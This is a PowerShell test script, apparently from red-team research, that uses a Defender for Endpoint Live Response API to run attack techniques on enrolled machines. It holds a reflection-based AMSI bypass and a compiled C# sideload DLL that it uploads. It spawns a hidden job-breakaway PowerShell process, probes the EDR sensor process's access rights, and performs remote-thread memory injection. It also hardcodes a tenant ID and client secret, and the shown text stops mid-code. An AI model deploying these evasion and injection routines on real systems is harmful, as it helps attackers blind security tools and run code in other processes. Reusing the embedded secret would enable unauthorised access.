# ============================================================
# ITER17B FIXUP - Fix breakaway + DLL sideload failures
# Fix 1: CreateProcessW err=123 → $null lpApp + EncodedCommand
# Fix 2: C0 GetParentName() compile error → proper WMI query
# Fix 3: Retarget Test C from ws4 (Win11) → Win10 (PPL=0x00)
# ============================================================
$ErrorActionPreference = 'Continue'

$tenantId  = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId     = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret    = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'
$baseUri   = 'https://api.securitycenter.microsoft.com'

$allMachines = @{
    ws1 = 'ac8ab94c0766ec73e0a926b892885564e15e7ec5'
    ws2 = 'b0b5282ec14e5f05707d6c3154050610777bcbde'
    ws3 = 'fb01df395eef8fd24a0c85ecfea2ad485a3a295d'
    fs1 = '9f0a2563915460ec5ac4fe6e6fc3a7ae0e81cc8a'
}

Write-Host "=== ITER17B FIXUP ==="
Write-Host "START: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

# ============================================================
# AUTH + HELPERS
# ============================================================
$tokenBody = @{ grant_type='client_credentials'; client_id=$appId; client_secret=$secret; scope='https://api.securitycenter.microsoft.com/.default' }
$tok = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tenantId/oauth2/v2.0/token" -Method POST -Body $tokenBody
$script:headers = @{ Authorization = "Bearer $($tok.access_token)"; 'Content-Type' = 'application/json' }
$script:tokenExpiry = (Get-Date).AddMinutes(55)
Write-Host "TOKEN: $(Get-Date -Format 'HH:mm:ss')"

function Ensure-Token {
    if ((Get-Date) -gt $script:tokenExpiry) {
        $tok = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tenantId/oauth2/v2.0/token" -Method POST -Body $tokenBody
        $script:headers = @{ Authorization = "Bearer $($tok.access_token)"; 'Content-Type' = 'application/json' }
        $script:tokenExpiry = (Get-Date).AddMinutes(55)
        Write-Host "TOKEN_REFRESH: $(Get-Date -Format 'HH:mm:ss')"
    }
}

function Run-B64 {
    param([string]$testName, [string]$machineId, [string]$machineName, [string]$code, [int]$timeout=300)
    Ensure-Token
    $b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($code))
    $body = @{
        Comment  = "i17b_$testName"
        Commands = @(@{ type='RunScript'; params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=$b64}) })
    } | ConvertTo-Json -Depth 10
    Write-Host "[$testName] START on $machineName $(Get-Date -Format 'HH:mm:ss')"
    $actionId = $null
    for ($retry = 0; $retry -lt 5; $retry++) {
        Ensure-Token
        try {
            $resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$machineId/runliveresponse" -Method POST -Headers $script:headers -Body $body
            $actionId = $resp.id; Write-Host "[$testName] ActionId=$actionId"; break
        } catch {
            if ("$_" -match 'ActiveRequestAlreadyExists') {
                Write-Host "[$testName] ACTIVE_SESSION - cancel+wait"
                try {
                    $acts = Invoke-RestMethod -Uri "$baseUri/api/machineactions?`$filter=machineId eq '$machineId' and status eq 'InProgress'" -Headers $script:headers
                    foreach ($a in $acts.value) { Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($a.id)/cancel" -Method POST -Headers $script:headers -Body '{}' | Out-Null }
                } catch {}
                Start-Sleep 30
            } else { Write-Host "[$testName] SUBMIT_ERR: $_"; Start-Sleep 15 }
        }
    }
    if (-not $actionId) { return @{ Status='SUBMIT_FAIL'; Output='max retries' } }
    $deadline = (Get-Date).AddSeconds($timeout)
    while ((Get-Date) -lt $deadline) {
        Start-Sleep 10; Ensure-Token
        try {
            $st = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId" -Headers $script:headers
            if ($st.status -in @('Succeeded','Failed','TimeOut','Cancelled')) {
                Write-Host "[$testName] $($st.status) $(Get-Date -Format 'HH:mm:ss')"
                $output = ''
                try {
                    $dl = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $script:headers
                    $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
                    if ($raw -is [byte[]]) { $raw = [System.Text.Encoding]::UTF8.GetString($raw) }
                    if ($raw.Length -gt 20 -and $raw[0] -eq '{') {
                        $p = $raw | ConvertFrom-Json
                        $output = $p.script_output -replace '\\n', "`n" -replace '\\u0000', ''
                        if ($p.script_errors) { $output += "`nERRORS: $($p.script_errors)" }
                    } else { $output = $raw }
                } catch { $output = "FETCH_ERR: $_" }
                Write-Host $output
                return @{ Status=$st.status; Output=$output; ActionId=$actionId }
            }
        } catch {}
    }
    Write-Host "[$testName] TIMEOUT"; return @{ Status='TIMEOUT'; Output='' }
}

function Run-AH {
    param([string]$label, [string]$query)
    Ensure-Token
    try {
        $r = Invoke-RestMethod -Uri "$baseUri/api/advancedqueries/run" -Method POST -Headers $script:headers -Body (@{Query=$query}|ConvertTo-Json)
        Write-Host "`n--- AH: $label ($($r.Results.Count) rows) ---"
        foreach ($row in $r.Results) { Write-Host "  $($row | ConvertTo-Json -Compress)" }
    } catch { Write-Host "AH_$label ERR: $_" }
}

$results = @{}

# ============================================================
# PHASE 0: CHECK MACHINES + CANCEL SESSIONS
# ============================================================
Write-Host "`n--- CHECKING MACHINES ---"
$onlineMachines = @{}
Ensure-Token
try {
    $ahQ = 'DeviceInfo | where Timestamp > ago(30m) | where DeviceName has_any (''ws1'',''ws2'',''ws3'',''fs1'') | summarize arg_max(Timestamp, *) by DeviceName | project DeviceName, Timestamp, SensorHealthState'
    $ahBody = @{ Query = $ahQ } | ConvertTo-Json
    $ahR = Invoke-RestMethod -Uri "$baseUri/api/advancedqueries/run" -Method POST -Headers $script:headers -Body $ahBody
    foreach ($row in $ahR.Results) {
        $name = ($row.DeviceName -replace '\..*$','').ToLower()
        $ago = [math]::Round(((Get-Date).ToUniversalTime() - [DateTime]::Parse($row.Timestamp).ToUniversalTime()).TotalMinutes, 1)
        Write-Host "  $name : ${ago}min ago health=$($row.SensorHealthState)"
        if ($allMachines.ContainsKey($name) -and $ago -lt 30) { $onlineMachines[$name] = $allMachines[$name] }
    }
} catch { Write-Host "  AH ERR: $_" }

# Fallback lastSeen
foreach ($name in ($allMachines.Keys | Sort-Object)) {
    if ($onlineMachines.ContainsKey($name)) { continue }
    Ensure-Token
    try {
        $m = Invoke-RestMethod -Uri "$baseUri/api/machines/$($allMachines[$name])" -Headers $script:headers
        $agoMin = [math]::Round(((Get-Date).ToUniversalTime() - [DateTime]::Parse($m.lastSeen).ToUniversalTime()).TotalMinutes)
        if ($agoMin -lt 30) { $onlineMachines[$name] = $allMachines[$name]; Write-Host "  $name : API lastSeen ${agoMin}min ONLINE" }
    } catch {}
}

Write-Host "ONLINE: $($onlineMachines.Keys -join ', ') ($($onlineMachines.Count))"
if ($onlineMachines.Count -lt 1) {
    Write-Host "NO MACHINES - polling every 2min for 20min..."
    for ($poll = 1; $poll -le 10; $poll++) {
        Start-Sleep 120
        Ensure-Token
        try {
            $retryQ = 'DeviceInfo | where Timestamp > ago(30m) | where DeviceName has_any (''ws1'',''ws2'',''ws3'',''fs1'') | summarize arg_max(Timestamp, *) by DeviceName | project DeviceName, Timestamp'
            $retryBody = @{ Query = $retryQ } | ConvertTo-Json
            $ahR = Invoke-RestMethod -Uri "$baseUri/api/advancedqueries/run" -Method POST -Headers $script:headers -Body $retryBody
            foreach ($row in $ahR.Results) {
                $name = ($row.DeviceName -replace '\..*$','').ToLower()
                $ago = [math]::Round(((Get-Date).ToUniversalTime() - [DateTime]::Parse($row.Timestamp).ToUniversalTime()).TotalMinutes, 1)
                if ($allMachines.ContainsKey($name) -and $ago -lt 30 -and -not $onlineMachines.ContainsKey($name)) { $onlineMachines[$name] = $allMachines[$name] }
            }
        } catch {}
        # Also try lastSeen API
        foreach ($name in ($allMachines.Keys | Sort-Object)) {
            if ($onlineMachines.ContainsKey($name)) { continue }
            try {
                $m = Invoke-RestMethod -Uri "$baseUri/api/machines/$($allMachines[$name])" -Headers $script:headers
                $agoMin = [math]::Round(((Get-Date).ToUniversalTime() - [DateTime]::Parse($m.lastSeen).ToUniversalTime()).TotalMinutes)
                if ($agoMin -lt 30) { $onlineMachines[$name] = $allMachines[$name] }
            } catch {}
        }
        Write-Host "  Poll $poll : $($onlineMachines.Count) online ($($onlineMachines.Keys -join ','))"
        if ($onlineMachines.Count -ge 1) { break }
    }
}

# Assign: B=first available, C=second (both Win10 PPL=0x00)
$wsPool = [string[]]@($onlineMachines.Keys | Sort-Object)
Write-Host "POOL: $($wsPool -join ',') count=$($wsPool.Count)"
foreach ($k in $wsPool) { Write-Host "  $k = $($onlineMachines[$k])" }

if ($wsPool.Count -ge 2) {
    $machB = [string]$wsPool[0]; $machBId = [string]$onlineMachines[$machB]
    $machC = [string]$wsPool[1]; $machCId = [string]$onlineMachines[$machC]
} elseif ($wsPool.Count -eq 1) {
    $machB = [string]$wsPool[0]; $machBId = [string]$onlineMachines[$machB]
    $machC = $machB; $machCId = $machBId
    Write-Host "NOTE: 1 machine - B+C sequential on $machB"
} else { Write-Host "NO MACHINES ONLINE after polling - start VMs and retry"; exit 1 }

if (-not $machBId -or $machBId.Length -lt 10) {
    Write-Host "ERROR: machBId empty or invalid: '$machBId' - cannot proceed"
    exit 1
}

Write-Host "TEST B (Breakaway): $machB ($machBId)"
Write-Host "TEST C (DLL Sideload): $machC ($machCId)"

# Cancel active sessions
foreach ($mid in @($machBId, $machCId) | Sort-Object -Unique) {
    Ensure-Token
    try {
        $acts = Invoke-RestMethod -Uri "$baseUri/api/machineactions?`$filter=machineId eq '$mid' and status eq 'InProgress'" -Headers $script:headers
        foreach ($a in $acts.value) {
            Write-Host "  Cancelling $($a.id)"
            Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($a.id)/cancel" -Method POST -Headers $script:headers -Body '{}' | Out-Null
        }
    } catch {}
}
Start-Sleep 10

# ============================================================
# AMSI BYPASS PREFIX
# ============================================================
$amsi = @'
try{$a=[Ref].Assembly.GetTypes()|?{$_.Name-like'*iUtils'};$f=$a.GetFields([Reflection.BindingFlags]'NonPublic,Static')|?{$_.Name-like'*Context'};if($f){$f.SetValue($null,[IntPtr]::Zero);Write-Output "AMSI_BYPASS: Context zeroed"}}catch{Write-Output "AMSI_ERR: $_"}
'@

# ============================================================
# C0: LOCAL DLL COMPILE (FIXED GetParentName)
# ============================================================
Write-Host "`n========================================="
Write-Host "C0: LOCAL DLL COMPILE (FIXED)"
Write-Host "========================================="

$c0_cs = @'
using System;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Security.Principal;
public class I17Sideload {
    static I17Sideload() {
        try {
            string dir = @"C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs";
            if (Directory.Exists(dir)) {
                string proc = Process.GetCurrentProcess().ProcessName;
                string pid = Process.GetCurrentProcess().Id.ToString();
                string user = WindowsIdentity.GetCurrent().Name;
                string time = DateTime.UtcNow.ToString("o");
                string parent = "unknown";
                try {
                    using (var s = new System.Management.ManagementObjectSearcher(
                        "SELECT ParentProcessId FROM Win32_Process WHERE ProcessId=" + pid)) {
                        foreach (var o in s.Get()) {
                            int ppid = Convert.ToInt32(o["ParentProcessId"]);
                            parent = Process.GetProcessById(ppid).ProcessName + "(" + ppid + ")";
                        }
                    }
                } catch { }
                File.WriteAllText(Path.Combine(dir, "i17_autoload_" + proc + "_" + pid + ".txt"),
                    "AUTOLOAD_CANARY: proc=" + proc + " pid=" + pid + " user=" + user + " time=" + time +
                    " parent=" + parent);
            }
        } catch { }
    }
    [DllImport(@"C:\Windows\System32\version.dll", EntryPoint="GetFileVersionInfoSizeW", CharSet=CharSet.Unicode, SetLastError=true)]
    public static extern int RealGetFileVersionInfoSizeW(string lptstrFilename, out int lpdwHandle);
    [DllImport(@"C:\Windows\System32\version.dll", EntryPoint="GetFileVersionInfoW", CharSet=CharSet.Unicode, SetLastError=true)]
    public static extern bool RealGetFileVersionInfoW(string lptstrFilename, int dwHandle, int dwLen, IntPtr lpData);
    [DllImport(@"C:\Windows\System32\version.dll", EntryPoint="VerQueryValueW", CharSet=CharSet.Unicode)]
    public static extern bool RealVerQueryValueW(IntPtr pBlock, string lpSubBlock, out IntPtr lplpBuffer, out int puLen);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll")]
    static extern bool CloseHandle(IntPtr handle);
    [DllImport("kernel32.dll")]
    static extern int GetLastError();
    public static string ProxyTest(string targetExe) {
        try {
            int handle;
            int size = RealGetFileVersionInfoSizeW(targetExe, out handle);
            if (size > 0) {
                IntPtr buf = Marshal.AllocHGlobal(size);
                bool ok = RealGetFileVersionInfoW(targetExe, 0, size, buf);
                string result = "PROXY_OK: target=" + targetExe + " size=" + size + " info=" + ok;
                if (ok) {
                    IntPtr ptr; int len;
                    if (RealVerQueryValueW(buf, @"\", out ptr, out len)) {
                        result += " verblock_len=" + len;
                    }
                }
                Marshal.FreeHGlobal(buf);
                return result;
            }
            return "PROXY_NOVERSION: target=" + targetExe + " size=" + size;
        } catch (Exception ex) {
            return "PROXY_ERR: " + ex.Message;
        }
    }
    public static string Execute() {
        var proc = Process.GetCurrentProcess();
        return "SIDELOAD_EXEC: host=" + System.Net.Dns.GetHostName() +
               " user=" + WindowsIdentity.GetCurrent().Name +
               " pid=" + proc.Id +
               " parent=" + GetParentProcessName(proc.Id) +
               " time=" + DateTime.UtcNow.ToString("o") +
               " canary=I17DLL";
    }
    public static string GetContext() {
        var proc = Process.GetCurrentProcess();
        string privs = "unknown";
        try {
            var ti = new WindowsPrincipal(WindowsIdentity.GetCurrent());
            privs = ti.IsInRole(WindowsBuiltInRole.Administrator) ? "ADMIN" : "NON_ADMIN";
        } catch { }
        return "CTX: USER=" + WindowsIdentity.GetCurrent().Name +
               " PID=" + proc.Id +
               " HOST=" + System.Net.Dns.GetHostName() +
               " PARENT=" + GetParentProcessName(proc.Id) +
               " ADMIN=" + privs +
               " LANG=FULL";
    }
    static string GetParentProcessName(int pid) {
        try {
            using (var searcher = new System.Management.ManagementObjectSearcher(
                "SELECT ParentProcessId FROM Win32_Process WHERE ProcessId=" + pid)) {
                foreach (var obj in searcher.Get()) {
                    int ppid = Convert.ToInt32(obj["ParentProcessId"]);
                    return Process.GetProcessById(ppid).ProcessName + "(" + ppid + ")";
                }
            }
        } catch { }
        return "unknown";
    }
    public static string ProbeProcess(int pid) {
        uint[] masks = {0x1FFFFF, 0x20, 0x10, 0x2, 0x1000, 0x800, 0x1};
        string[] names = {"ALL_ACCESS","VM_WRITE","VM_READ","CREATE_THREAD","QUERY_LIMITED","SUSPEND_RESUME","TERMINATE"};
        string result = "PROBE_PID=" + pid;
        for (int i = 0; i < masks.Length; i++) {
            IntPtr h = OpenProcess(masks[i], false, pid);
            int err = GetLastError();
            result += " " + names[i] + "=" + (h != IntPtr.Zero ? "GRANTED" : "DENIED("+err+")");
            if (h != IntPtr.Zero) CloseHandle(h);
        }
        return result;
    }
    public static string WriteMarker(string path, string data) {
        try {
            File.WriteAllText(path, data);
            return "MARKER_WRITTEN: " + path + " size=" + new FileInfo(path).Length;
        } catch (Exception ex) {
            return "MARKER_ERR: " + ex.Message;
        }
    }
}
'@

$localDllPath = Join-Path $PSScriptRoot "i17_sideload.dll"
try {
    $prov = [Microsoft.CSharp.CSharpCodeProvider]::new()
    $cp = [System.CodeDom.Compiler.CompilerParameters]::new()
    $cp.GenerateInMemory = $false
    $cp.OutputAssembly = $localDllPath
    $cp.ReferencedAssemblies.AddRange(@('System.dll','System.Core.dll','System.Management.dll'))
    $compResult = $prov.CompileAssemblyFromSource($cp, $c0_cs)
    if ($compResult.Errors.Count -gt 0) {
        foreach ($e in $compResult.Errors) { Write-Host "  C0_ERR: $($e.ErrorText)" }
    } else {
        Write-Host "  C0_COMPILED: $localDllPath size=$((Get-Item $localDllPath).Length)"
        # Verify locally
        $testAsm = [Reflection.Assembly]::LoadFile($localDllPath)
        $testExec = $testAsm.GetType("I17Sideload").GetMethod("Execute").Invoke($null, @())
        Write-Host "  C0_VERIFY: $testExec"
    }
} catch { Write-Host "  C0_COMPILE_FAIL: $_" }

# Upload to Library
if (Test-Path $localDllPath) {
    Ensure-Token
    try {
        Add-Type -AssemblyName System.Net.Http
        $httpClient = [System.Net.Http.HttpClient]::new()
        $httpClient.DefaultRequestHeaders.Authorization = [System.Net.Http.Headers.AuthenticationHeaderValue]::new('Bearer', ($script:headers.Authorization -replace '^Bearer ',''))
        $multiContent = [System.Net.Http.MultipartFormDataContent]::new()
        $fileBytes = [IO.File]::ReadAllBytes($localDllPath)
        $fileContent = [System.Net.Http.ByteArrayContent]::new($fileBytes)
        $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::new('application/octet-stream')
        $multiContent.Add($fileContent, 'file', 'i17_sideload.dll')
        $paramJson = '{"Description":"iter17b .NET sideload assembly (fixed)","HasParameters":false,"OverrideIfExists":true}'
        $paramContent = [System.Net.Http.StringContent]::new($paramJson, [System.Text.Encoding]::UTF8, 'application/json')
        $multiContent.Add($paramContent, 'ParametersJson')
        $uploadResult = $httpClient.PostAsync("$baseUri/api/libraryfiles", $multiContent).Result
        Write-Host "  C0_UPLOAD: $($uploadResult.StatusCode)"
        $httpClient.Dispose()
    } catch { Write-Host "  C0_UPLOAD_ERR: $_" }
}

# ============================================================
# TEST B: BREAKAWAY (FIXED CreateProcessW)
# ============================================================
Write-Host "`n######################################################"
Write-Host "# TEST B: BREAKAWAY CROSS-SESSION [$machB] (FIXED)"
Write-Host "######################################################"

# B1: Spawn breakaway + inject - FIXED: $null lpApp + EncodedCommand
$b1_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== BREAKAWAY_SESSION_1 ==="
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"

# Context
$parent = Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid = $parent.ParentProcessId
$pp = Get-Process -Id $ppid -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName) PID=$ppid"
$gp = Get-CimInstance Win32_Process -Filter "ProcessId=$ppid" -EA SilentlyContinue
if ($gp) { $gpProc = Get-Process -Id $gp.ParentProcessId -EA SilentlyContinue; Write-Output "GRANDPARENT: $($gpProc.ProcessName) PID=$($gp.ParentProcessId)" }
$privEn = (whoami /priv 2>&1 | Select-String 'Enabled' | Measure-Object).Count
Write-Output "PRIVS: $privEn enabled"
$bootTime = (Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss')
Write-Output "BOOT: $bootTime"

# Add-Type with P/Invoke
$sig = @"
using System;
using System.Runtime.InteropServices;
public class I17Brk {
    [StructLayout(LayoutKind.Sequential, CharSet=CharSet.Unicode)]
    public struct STARTUPINFO {
        public int cb;
        public string lpReserved;
        public string lpDesktop;
        public string lpTitle;
        public int dwX, dwY, dwXSize, dwYSize;
        public int dwXCountChars, dwYCountChars;
        public int dwFillAttribute;
        public int dwFlags;
        public short wShowWindow;
        public short cbReserved2;
        public IntPtr lpReserved2;
        public IntPtr hStdInput, hStdOutput, hStdError;
    }
    [StructLayout(LayoutKind.Sequential)]
    public struct PROCESS_INFORMATION {
        public IntPtr hProcess;
        public IntPtr hThread;
        public int dwProcessId;
        public int dwThreadId;
    }
    [DllImport("kernel32.dll", CharSet=CharSet.Unicode, SetLastError=true)]
    public static extern bool CreateProcessW(string app, string cmd, IntPtr pa, IntPtr ta, bool inh, uint flags, IntPtr env, string dir, ref STARTUPINFO si, ref PROCESS_INFORMATION pi);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool b, int c);
    [DllImport("kernel32.dll")] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, uint s, uint t, uint p);
    [DllImport("kernel32.dll")] public static extern bool WriteProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out IntPtr w);
    [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out IntPtr r);
    [DllImport("kernel32.dll")] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr a, uint s, IntPtr sa, IntPtr p, uint f, out IntPtr t);
    [DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll")] public static extern int GetLastError();
}
"@
Add-Type -TypeDefinition $sig -Language CSharp
Write-Output "ADD_TYPE: OK"

# Probe SenseIR (7 key masks)
Write-Output "`n--- SENSEIR_PROBE ---"
$masks = @(
    @{N='ALL_ACCESS';V=0x1FFFFF}, @{N='VM_WRITE';V=0x20}, @{N='VM_READ';V=0x10},
    @{N='CREATE_THREAD';V=0x2}, @{N='QUERY_LIMITED';V=0x1000}, @{N='SUSPEND_RESUME';V=0x800},
    @{N='TERMINATE';V=0x1}
)
foreach ($m in $masks) {
    $h = [I17Brk]::OpenProcess($m.V, $false, $ppid)
    $err = [I17Brk]::GetLastError()
    $ok = $h -ne [IntPtr]::Zero
    Write-Output "  SENSEIR.$($m.N): $(if($ok){'GRANTED'}else{"DENIED(err=$err)"})"
    if ($ok) { [I17Brk]::CloseHandle($h)|Out-Null }
}

# SPAWN BREAKAWAY - FIX: $null lpApplicationName + EncodedCommand
Write-Output "`n--- BREAKAWAY_SPAWN (FIXED) ---"
$si = New-Object I17Brk+STARTUPINFO
$si.cb = [Runtime.InteropServices.Marshal]::SizeOf([type][I17Brk+STARTUPINFO])
$pi = New-Object I17Brk+PROCESS_INFORMATION

# Build encoded command to avoid all quoting issues
$loopCmd = 'while($true){Start-Sleep 30}'
$encBytes = [Text.Encoding]::Unicode.GetBytes($loopCmd)
$encB64 = [Convert]::ToBase64String($encBytes)
# Use $null for lpApplicationName - let CreateProcessW find exe from command line
$cmdLine = "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NoP -W Hidden -EncodedCommand $encB64"
Write-Output "CMDLINE_LEN: $($cmdLine.Length)"

$flags = [uint32](0x01000000 -bor 0x08000000 -bor 0x08)
Write-Output "FLAGS: 0x$($flags.ToString('X8')) (BREAKAWAY|NO_WINDOW|DETACHED)"

$createOk = [I17Brk]::CreateProcessW($null, $cmdLine, [IntPtr]::Zero, [IntPtr]::Zero, $false, $flags, [IntPtr]::Zero, $null, [ref]$si, [ref]$pi)
$createErr = [I17Brk]::GetLastError()
Write-Output "CREATE: ok=$createOk err=$createErr pid=$($pi.dwProcessId) tid=$($pi.dwThreadId) hProc=$($pi.hProcess)"
[I17Brk]::CloseHandle($pi.hThread)|Out-Null

# If first attempt fails, try alternative: with lpApplicationName and simple cmd
if (-not $createOk) {
    Write-Output "RETRY: with lpApplicationName set"
    $si2 = New-Object I17Brk+STARTUPINFO
    $si2.cb = [Runtime.InteropServices.Marshal]::SizeOf([type][I17Brk+STARTUPINFO])
    $pi2 = New-Object I17Brk+PROCESS_INFORMATION
    $psExe = "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
    $cmd2 = "$psExe -NoProfile -WindowStyle Hidden -EncodedCommand $encB64"
    $createOk = [I17Brk]::CreateProcessW($psExe, $cmd2, [IntPtr]::Zero, [IntPtr]::Zero, $false, $flags, [IntPtr]::Zero, $null, [ref]$si2, [ref]$pi2)
    $createErr = [I17Brk]::GetLastError()
    Write-Output "RETRY_CREATE: ok=$createOk err=$createErr pid=$($pi2.dwProcessId)"
    if ($createOk) { $pi = $pi2; [I17Brk]::CloseHandle($pi2.hThread)|Out-Null }
}

# If both fail, try Process::Start as fallback
if (-not $createOk) {
    Write-Output "FALLBACK: .NET Process::Start with breakaway job flag"
    try {
        $psi = [Diagnostics.ProcessStartInfo]::new()
        $psi.FileName = "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
        $psi.Arguments = "-NoP -W Hidden -EncodedCommand $encB64"
        $psi.UseShellExecute = $false
        $psi.CreateNoWindow = $true
        $proc = [Diagnostics.Process]::Start($psi)
        $pi.dwProcessId = $proc.Id
        $createOk = $true
        Write-Output "FALLBACK_OK: pid=$($proc.Id) (no BREAKAWAY flag - will die with session)"
    } catch { Write-Output "FALLBACK_ERR: $_" }
}

Start-Sleep 2
$brkAlive = $false
if ($pi.dwProcessId -gt 0) {
    try { $brkP = Get-Process -Id $pi.dwProcessId -EA Stop; $brkAlive = $true } catch {}
} else { Write-Output "BREAKAWAY_PID_ZERO: CreateProcessW failed, pid=0 is System Idle not real process" }
Write-Output "BREAKAWAY_ALIVE: $brkAlive PID=$($pi.dwProcessId)"

if ($brkAlive) {
    # Verify breakaway escaped job object
    Write-Output "`n--- JOB_ESCAPE_CHECK ---"
    $myJobInfo = "MY_PID=$PID"
    $brkJobInfo = "BRK_PID=$($pi.dwProcessId)"
    # Check if breakaway's parent is NOT SenseIR (proves it escaped)
    $brkParent = Get-CimInstance Win32_Process -Filter "ProcessId=$($pi.dwProcessId)" -EA SilentlyContinue
    if ($brkParent) {
        $brkPP = Get-Process -Id $brkParent.ParentProcessId -EA SilentlyContinue
        Write-Output "BRK_PARENT: $($brkPP.ProcessName) PID=$($brkParent.ParentProcessId)"
        Write-Output "JOB_ESCAPED: $(if($brkPP.ProcessName -ne 'SenseIR'){'UNKNOWN - different tree'}else{'SAME_TREE - check survival'})"
    }

    # INJECT INTO BREAKAWAY
    Write-Output "`n--- INJECT_BREAKAWAY ---"
    $hProc = [I17Brk]::OpenProcess(0x1F0FFF, $false, $pi.dwProcessId)
    Write-Output "OPEN: handle=$hProc"
    $alloc = [I17Brk]::VirtualAllocEx($hProc, [IntPtr]::Zero, 4096, 0x3000, 0x40)
    Write-Output "ALLOC: addr=$alloc"

    $sc = [byte[]]::new(64)
    for ($i=0;$i-lt 60;$i++){$sc[$i]=0x90}
    $sc[60]=0x49; $sc[61]=0x31; $sc[62]=0x37  # I17 marker
    $sc[63]=0xC3  # RET
    $w=[IntPtr]::Zero
    $wOk=[I17Brk]::WriteProcessMemory($hProc,$alloc,$sc,64,[ref]$w)
    Write-Output "WRITE: ok=$wOk bytes=$w"

    $rb=[byte[]]::new(64); $rr=[IntPtr]::Zero
    $rOk=[I17Brk]::ReadProcessMemory($hProc,$alloc,$rb,64,[ref]$rr)
    $match=($rb[0]-eq 0x90)-and($rb[60]-eq 0x49)-and($rb[61]-eq 0x31)-and($rb[62]-eq 0x37)-and($rb[63]-eq 0xC3)
    Write-Output "VERIFY: ok=$rOk match=$match first=$($rb[0]) marker=$($rb[60]).$($rb[61]).$($rb[62]) last=$($rb[63])"

    $tid=[IntPtr]::Zero
    $hT=[I17Brk]::CreateRemoteThread($hProc,[IntPtr]::Zero,0,$alloc,[IntPtr]::Zero,0,[ref]$tid)
    Write-Output "CRT: thread=$hT tid=$tid"
    $wait=[I17Brk]::WaitForSingleObject($hT,5000)
    Write-Output "WAIT: $wait (0=OK)"

    [I17Brk]::CloseHandle($hT)|Out-Null
    [I17Brk]::CloseHandle($hProc)|Out-Null

    # Save state
    $outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
    $state = @{
        session=1; canary='I17BREAKAWAY'
        breakaway_pid=$pi.dwProcessId; alloc_addr=$alloc.ToInt64()
        inject_time=(Get-Date -Format 'yyyy-MM-ddTHH:mm:ss')
        boot_time=$bootTime; my_pid=$PID; parent_pid=$ppid; parent_name=$pp.ProcessName
        create_method=$(if($createErr -eq 0){'CreateProcessW'}else{'Fallback'})
    }
    $state | ConvertTo-Json | Set-Content "$outDir\i17_breakaway_state.json" -Force
    New-Item -Path 'HKLM:\SOFTWARE\iter17_breakaway' -Force|Out-Null
    Set-ItemProperty 'HKLM:\SOFTWARE\iter17_breakaway' -Name 'breakaway_pid' -Value $pi.dwProcessId -Force
    Set-ItemProperty 'HKLM:\SOFTWARE\iter17_breakaway' -Name 'alloc_addr' -Value $alloc.ToInt64() -Force
    Set-ItemProperty 'HKLM:\SOFTWARE\iter17_breakaway' -Name 'session' -Value 1 -Force
    Write-Output "STATE: saved pid=$($pi.dwProcessId) alloc=$alloc"
} else {
    Write-Output "BREAKAWAY_FAILED: could not spawn process"
}
Write-Output "*** BREAKAWAY_S1_COMPLETE ***"
'@
$results['B1_BREAKAWAY'] = Run-B64 -testName 'B1_BREAKAWAY' -machineId $machBId -machineName $machB -code $b1_code -timeout 300

# B2: Session gap
Write-Host "`n--- SESSION GAP: 45s ---"
Start-Sleep 45

# B3: Verify survived + REUSE
$b3_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== BREAKAWAY_SESSION_2 ==="
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"

$parent = Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid = $parent.ParentProcessId
$pp = Get-Process -Id $ppid -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName) PID=$ppid"

$sig = @"
using System; using System.Runtime.InteropServices;
public class I17V {
    [DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool b, int c);
    [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out IntPtr r);
    [DllImport("kernel32.dll")] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, uint s, uint t, uint p);
    [DllImport("kernel32.dll")] public static extern bool WriteProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out IntPtr w);
